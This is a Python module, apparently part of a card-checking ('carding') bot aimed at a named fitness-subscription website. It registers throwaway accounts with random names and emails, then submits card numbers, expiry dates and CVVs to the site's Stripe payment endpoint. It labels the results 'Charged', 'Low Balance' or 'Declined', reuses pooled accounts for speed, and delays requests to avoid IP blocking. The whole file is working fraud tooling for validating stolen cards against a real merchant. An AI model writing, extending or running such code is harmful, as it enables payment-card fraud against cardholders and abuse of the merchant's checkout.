import asyncio
import json
import aiohttp
import random
import string
import time
from yarl import URL
from GlobalVariables import STRIPE_CHARGE_AVAILABLE_ACCOUNTS, STRIPE_CHARGE_ACCOUNT_LOCK

async def get_available_stripe_charge_account():
    """
    Gets an available account from the pool or registers a new one if needed.
    Returns (account_data, is_new_account)
    """
    global STRIPE_CHARGE_AVAILABLE_ACCOUNTS
    
    async with STRIPE_CHARGE_ACCOUNT_LOCK:
        # Find an account with less than 3 cards used
        for account in STRIPE_CHARGE_AVAILABLE_ACCOUNTS:
            if account["cards_used"] < 3:
                return account, False
        
        # No available account, need to register a new one
        return None, True


async def register_new_stripe_charge_account():
    """
    Registers a new account and adds it to the available accounts pool.
    Returns account_data or None if registration failed.
    """
    global STRIPE_CHARGE_AVAILABLE_ACCOUNTS
    
    async with aiohttp.ClientSession() as session:
        account_data, error = await register_stripe_charge_account(session)
        if account_data is None:
            return None
        
        # Add to available accounts pool
        async with STRIPE_CHARGE_ACCOUNT_LOCK:
            STRIPE_CHARGE_AVAILABLE_ACCOUNTS.append(account_data)
        
        return account_data


async def mark_stripe_charge_account_used(account_data):
    """
    Marks an account as used (increments cards_used counter).
    """
    global STRIPE_CHARGE_AVAILABLE_ACCOUNTS
    
    async with STRIPE_CHARGE_ACCOUNT_LOCK:
        # Find and update the account
        for account in STRIPE_CHARGE_AVAILABLE_ACCOUNTS:
            if (account["f"] == account_data["f"] and 
                account["l"] == account_data["l"] and 
                account["e"] == account_data["e"]):
                account["cards_used"] += 1
                
                # Remove from pool if fully used
                if account["cards_used"] >= 3:
                    STRIPE_CHARGE_AVAILABLE_ACCOUNTS.remove(account)
                break


async def register_stripe_charge_account(session):
    """
    Registers a new account for Stripe Charge gateway and returns account data.
    """
    try:
        # Get the registration page directly (same as user's working code)
        reg_response = await session.get("https://www.lagreeod.com/subscribe")
        if reg_response.status != 200:
            return None, "Failed to access registration page"
        
        # Generate random user data
        first_names = ["Alex", "John", "Jane", "Emily", "Mark", "Linda"]
        last_names = ["Walker", "Smith", "Doe", "Brown", "Herrera", "Johnson"]
        
        f = random.choice(first_names)
        l = random.choice(last_names)
        e = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10)) + "@gmail.com"
        p = ''.join(random.choices(string.ascii_letters + string.digits, k=12))
        
        # Register user with minimal headers (same as user's working code)
        reg_data = {
            "subscription_type": "Weekly Subscription",
            "firstname": f,
            "lastname": l,
            "email": e,
            "password": p
        }
        
        reg_headers = {
            "x-requested-with": "XMLHttpRequest"
        }
        
        reg_result = await session.post(
            "https://www.lagreeod.com/register/validate_subscribe_step_1",
            headers=reg_headers,
            data=reg_data
        )
        
        if reg_result.status != 200:
            return None, "Registration failed"
        
        try:
            reg_json = await reg_result.json()
            if not reg_json.get("success"):
                return None, "Registration validation failed"
        except:
            return None, "Invalid registration response"
        
        # Get payment page
        payment_response = await session.get("https://www.lagreeod.com/subscribe-payment")
        if payment_response.status != 200:
            return None, "Failed to access payment page"
        
        # Get session numbers with minimal headers (same as user's working code)
        numbers_headers = {
            "x-requested-with": "XMLHttpRequest"
        }
        
        numbers_response = await session.get(
            "https://www.lagreeod.com/register/check_sess_numbers",
            headers=numbers_headers
        )
        
        if numbers_response.status != 200:
            return None, "Failed to get session numbers"
        
        try:
            numbers_json = await numbers_response.json()
            s1 = str(numbers_json.get("broj1", 0))
            sum_val = str(numbers_json.get("broj1", 0) + numbers_json.get("broj2", 0))
        except:
            return None, "Invalid session numbers response"
        
        # Return account data
        account_data = {
            "f": f,
            "l": l,
            "e": e,
            "p": p,
            "s1": s1,
            "sum_val": sum_val,
            "cards_used": 0
        }
        
        return account_data, None
        
    except Exception as e:
        return None, f"Registration error: {str(e)}"


async def check_card_stripe_charge(session, card_input):
    """
    Checks a card using the new Stripe Charge gateway method.
    Each card gets a fresh account registration (no account reuse).
    """
    start_time = time.time()
    
    try:
        # Parse card details
        card_parts = card_input.strip().split("|")
        if len(card_parts) != 4:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Invalid card format</b>", None, delay
        
        card_number, month, year, cvv = card_parts
        
        # Step 1: Get the registration page (same as user's working code)
        reg_response = await session.get("https://www.lagreeod.com/subscribe")
        if reg_response.status != 200:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Failed to access registration page</b>", None, delay
        
        # Step 2: Generate random user data (same as user's working code)
        first_names = ["Alex", "John", "Jane", "Emily", "Mark", "Linda"]
        last_names = ["Walker", "Smith", "Doe", "Brown", "Herrera", "Johnson"]
        
        f = random.choice(first_names)
        l = random.choice(last_names)
        e = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10)) + "@gmail.com"
        p = ''.join(random.choices(string.ascii_letters + string.digits, k=12))
        
        # Step 3: Register user (same as user's working code)
        reg_data = {
            "subscription_type": "Weekly Subscription",
            "firstname": f,
            "lastname": l,
            "email": e,
            "password": p
        }
        
        reg_headers = {
            "x-requested-with": "XMLHttpRequest"
        }
        
        reg_result = await session.post(
            "https://www.lagreeod.com/register/validate_subscribe_step_1",
            headers=reg_headers,
            data=reg_data
        )
        
        if reg_result.status != 200:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Registration failed</b>", None, delay
        
        try:
            reg_json = await reg_result.json()
            if not reg_json.get("success"):
                delay = round(time.time() - start_time, 2)
                return "Declined", card_input, "<b>Registration validation failed</b>", None, delay
        except:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Invalid registration response</b>", None, delay
        
        # Step 4: Get payment page (same as user's working code)
        payment_response = await session.get("https://www.lagreeod.com/subscribe-payment")
        if payment_response.status != 200:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Failed to access payment page</b>", None, delay
        
        # Step 5: Get session numbers (same as user's working code)
        numbers_headers = {
            "x-requested-with": "XMLHttpRequest",
            "referer": "https://www.lagreeod.com/subscribe-payment"
        }
        
        numbers_response = await session.get(
            "https://www.lagreeod.com/register/check_sess_numbers",
            headers=numbers_headers
        )
        
        if numbers_response.status != 200:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Failed to get session numbers</b>", None, delay
        
        try:
            numbers_json = await numbers_response.json()
            s1 = str(numbers_json.get("broj1", 0))
            sum_val = str(numbers_json.get("broj1", 0) + numbers_json.get("broj2", 0))
        except:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Invalid session numbers response</b>", None, delay
        
        # Step 6: Process payment (same as user's working code)
        payment_data = {
            "card[name]": f"{f} {l}",
            "card[number]": card_number,
            "card[exp_month]": month,
            "card[exp_year]": year[-2:],  # Use last 2 digits of year
            "card[cvc]": cvv,
            "coupon": "",
            "s1": s1,
            "sum": sum_val
        }
        
        payment_headers = {
            "x-requested-with": "XMLHttpRequest"
        }
        
        payment_result = await session.post(
            "https://www.lagreeod.com/register/validate_subscribe_step_3",
            headers=payment_headers,
            data=payment_data
        )
        
        if payment_result.status != 200:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Payment request failed</b>", None, delay
        
        try:
            result = await payment_result.json()
        except:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Invalid payment response</b>", None, delay
        
        # Step 7: Interpret the result (same as user's working code)
        rs = str(result).lower()
        m = result.get("message", "").lower()
        
        if result.get("success") is True:
            delay = round(time.time() - start_time, 2)
            return "Charged", card_input, "Charged 🔥", result, delay
        elif "requires_action" in rs:
            delay = round(time.time() - start_time, 2)
            return "Charged", card_input, "Charged 3D ✅", result, delay
        elif "your card does not support this type of purchase" in m:
            delay = round(time.time() - start_time, 2)
            return "Charged", card_input, "Charged 🚨", result, delay
        elif "couldn't charge your card" in m:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Failed to Charge ❌", result, delay
        elif "insufficient" in m and "funds" in m:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Low Balance 💰", result, delay
        elif "your card was declined" in m or '"code":"card_declined"' in rs:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Declined ❌", result, delay
        elif result.get("type") == "card_error" or "incorrect_number" in m:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Incorrect Details ❌", result, delay
        else:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Server Error ⚠️", result, delay
            
    except aiohttp.ClientError as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", card_input, f"<b>Network Error: {str(e)}</b>", None, delay
    except Exception as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", card_input, f"<b>Unexpected Error: {str(e)}</b>", None, delay


async def check_card_stripe_charge_with_account(session, card_input, account_data):
    """
    Checks a card using the Stripe Charge gateway with pre-registered account data.
    This is optimized for speed since it skips the registration step.
    """
    start_time = time.time()
    
    try:
        # Parse card details
        card_parts = card_input.strip().split("|")
        if len(card_parts) != 4:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Invalid card format</b>", None, delay
        
        card_number, month, year, cvv = card_parts
        
        # Use pre-registered account data (this is the speed optimization)
        f = account_data["f"]
        l = account_data["l"]
        s1 = account_data["s1"]
        sum_val = account_data["sum_val"]
        
        # Process payment directly (no registration needed - this makes it fast!)
        payment_data = {
            "card[name]": f"{f} {l}",
            "card[number]": card_number,
            "card[exp_month]": month,
            "card[exp_year]": year[-2:],  # Use last 2 digits of year
            "card[cvc]": cvv,
            "coupon": "",
            "s1": s1,
            "sum": sum_val
        }
        
        payment_headers = {
            "x-requested-with": "XMLHttpRequest",
            "referer": "https://www.lagreeod.com/subscribe-payment"
        }
        
        payment_result = await session.post(
            "https://www.lagreeod.com/register/validate_subscribe_step_3",
            headers=payment_headers,
            data=payment_data
        )
        
        if payment_result.status != 200:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Payment request failed</b>", None, delay
        
        try:
            result = await payment_result.json()
        except:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "<b>Invalid payment response</b>", None, delay
        
        # Interpret the result
        rs = str(result).lower()
        m = result.get("message", "").lower()
        
        if result.get("success") is True:
            delay = round(time.time() - start_time, 2)
            return "Charged", card_input, "Charged 🔥", result, delay
        elif "requires_action" in rs:
            delay = round(time.time() - start_time, 2)
            return "Charged", card_input, "Charged 3D ✅", result, delay
        elif "your card does not support this type of purchase" in m:
            delay = round(time.time() - start_time, 2)
            return "Charged", card_input, "Charged 🚨", result, delay
        elif "couldn't charge your card" in m:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Failed to Charge ❌", result, delay
        elif "insufficient" in m and "funds" in m:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Low Balance 💰", result, delay
        elif "your card was declined" in m or '"code":"card_declined"' in rs:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Declined ❌", result, delay
        elif result.get("type") == "card_error" or "incorrect_number" in m:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Incorrect Details ❌", result, delay
        else:
            delay = round(time.time() - start_time, 2)
            return "Declined", card_input, "Server Error ⚠️", result, delay
            
    except aiohttp.ClientError as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", card_input, f"<b>Network Error: {str(e)}</b>", None, delay
    except Exception as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", card_input, f"<b>Server Error ❌: {str(e)}</b>", None, delay 

async def check_cards_stripe_charge_sequential(session, cards_list):
    """
    Checks multiple cards sequentially with 1-second delay between each card.
    This prevents IP blocking by spacing out the requests.
    """
    results = []
    
    for i, card_input in enumerate(cards_list):
        # Check the current card
        result = await check_card_stripe_charge(session, card_input)
        results.append(result)
        
        # Add 1-second delay before processing next card (except for the last card)
        if i < len(cards_list) - 1:
            await asyncio.sleep(1)
    
    return results 